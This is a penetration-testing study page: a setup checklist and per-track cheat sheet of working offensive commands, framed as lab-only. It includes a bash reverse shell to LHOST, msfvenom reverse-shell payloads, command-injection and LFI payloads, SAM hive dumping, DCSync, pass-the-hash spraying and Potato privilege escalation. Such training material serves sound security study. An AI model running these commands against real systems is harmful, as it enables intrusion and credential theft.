---
title: Toolkit Setup and Cheat Sheet
status: draft
level: beginner
time: 45 min
created: 2026-12-20
prerequisites: []
tools: [nmap, ffuf, impacket, netexec, bloodhound, chisel, ligolo-ng]
lab-safe: yes
---

# 13-tools — Toolkit Setup and Cheat Sheet

> Parrot/Kali ship most of this. This page verifies the toolkit is present and
> gives a one-line reminder for each tool. It is a reference, not a lesson — the
> teaching lives in the numbered tracks.

## 1. Verify / install the core toolkit

Most tools are preinstalled on Parrot Security. Verify, and install anything missing:

```bash
# recon / web
which nmap ffuf gobuster feroxbuster whatweb nikto wpscan sqlmap || sudo apt install -y nmap ffuf gobuster feroxbuster whatweb nikto wpscan sqlmap

# smb / ad
which smbclient smbmap enum4linux-ng ldapsearch || sudo apt install -y smbclient smbmap enum4linux-ng ldap-utils
pipx install impacket                       # GetUserSPNs, secretsdump, psexec, wmiexec, ...
pipx install netexec                        # (the maintained CrackMapExec successor; command: nxc)
pipx install bloodhound-ce                  # or bloodhound-python collector

# password
which hashcat john hydra medusa cewl crunch hashid || sudo apt install -y hashcat john hydra medusa cewl crunch hashid
gzip -dk /usr/share/wordlists/rockyou.txt.gz 2>/dev/null   # unpack rockyou once

# pivoting / shells
which chisel proxychains4 sshuttle socat || sudo apt install -y proxychains4 sshuttle socat
# ligolo-ng + chisel: download the release binaries into 13-tools/ (agent for Windows too)

# wordlists
ls /usr/share/seclists 2>/dev/null || sudo apt install -y seclists
```

Stage the privesc helpers in one place so they're ready to serve (Lesson 03.04):

```bash
mkdir -p ~/redteam-serve && cd ~/redteam-serve
# linpeas.sh, winPEAS.exe, pspy64, PrintSpoofer64.exe, GodPotato, PowerView.ps1,
# SharpHound, chisel, ligolo agent  -> drop them here; `python3 -m http.server 80` serves all
```

## 2. One-line cheat sheet (by track)

**Recon (01)**
```bash
nmap -p- --min-rate 5000 -T4 -oN all.txt T; nmap -sCV -p<ports> -oN det.txt T
ffuf -w SecLists/.../common.txt -u http://T/FUZZ -e .php,.txt,.bak -mc 200,301,403
whatweb http://T ; curl -I http://T ; gobuster dir -u http://T -w common.txt -x php
```

**SMB / enum (01/07)**
```bash
smbclient -L //T/ -N ; smbmap -H T ; enum4linux-ng -A T
nxc smb T -u u -p p --shares --users ; nxc smb SUBNET -u u -p p
```

**Web (02)**
```bash
sqlmap -r req.txt --batch --dbs --dump      # after manual confirmation
# LFI: ?page=php://filter/convert.base64-encode/resource=config.php
# cmdi: ; id   | id   $(id)   `id`
```

**Exploitation / shells (03/10)**
```bash
searchsploit X Y ; searchsploit -x ID ; searchsploit -m ID
rlwrap nc -lvnp 443
bash -i >& /dev/tcp/LHOST/443 0>&1
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl-Z; stty raw -echo; fg; export TERM=xterm
python3 -m http.server 80 ; impacket-smbserver share . -smb2support
```

**Password (04)**
```bash
hashcat -m 0 h rockyou.txt        # MD5
hashcat -m 1000 h rockyou.txt     # NTLM
hashcat -m 1800 h rockyou.txt     # sha512crypt ($6$)
hashcat -m 13100 tgs rockyou.txt  # Kerberoast
hashcat -m 18200 asrep rockyou.txt# AS-REP
hydra -L users -p 'Pw!' T smb ; nxc smb T -u users -p 'Pw!' --continue-on-success
```

**Linux privesc (05)**
```bash
id; sudo -l; uname -a
find / -perm -4000 -type f 2>/dev/null ; getcap -r / 2>/dev/null
cat /etc/crontab ; ./pspy64 ; ./linpeas.sh | tee lp.out
# GTFOBins for sudo/SUID breakouts
```

**Windows privesc (06)**
```powershell
whoami /priv ; whoami /all ; systeminfo
.\winpeas.exe ; . .\PowerUp.ps1; Invoke-AllChecks
.\PrintSpoofer64.exe -i -c cmd ; .\GodPotato -cmd "C:\t\rev.exe"
reg save HKLM\SAM sam & reg save HKLM\SYSTEM sys ; impacket-secretsdump -sam sam -system sys LOCAL
```

**Active Directory (07)**
```bash
nxc ldap DC -u u -p p --bloodhound --collection All --dns-server DC
impacket-GetUserSPNs corp/u:pass -dc-ip DC -request
impacket-GetNPUsers corp/ -usersfile users.txt -dc-ip DC -no-pass -format hashcat
nxc smb SUBNET -u admin -H <NThash>        # hash spray, look for (Pwn3d!)
impacket-wmiexec corp/admin@HOST -hashes :<NThash>
impacket-secretsdump corp/admin@DC -just-dc    # DCSync
```

**Pivoting (08)**
```bash
ssh -fN -D 1080 u@pivot ; proxychains -q nmap -sT -Pn T
sshuttle -r u@pivot 10.10.20.0/24
# ligolo: proxy -selfcert -laddr 0.0.0.0:11601 ; agent -connect LHOST:11601 ; ip route add SUBNET dev ligolo
```

**Payloads (10)**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=L LPORT=443 -f exe -o r.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=L LPORT=443 -f elf -o r
# multi/handler with the MATCHING payload
```

## 3. Keep this current

When a tool rename/replace happens (CrackMapExec → NetExec/`nxc`, BloodHound CE,
etc.), update this file. Treat it as living. Note versions that mattered on a box
in `11-methodology/techniques-learned.md`.

## Ethics

Every tool here is for your lab subnet or an authorized engagement only. See
`01-docs/ETHICS-AND-LEGAL.md`.
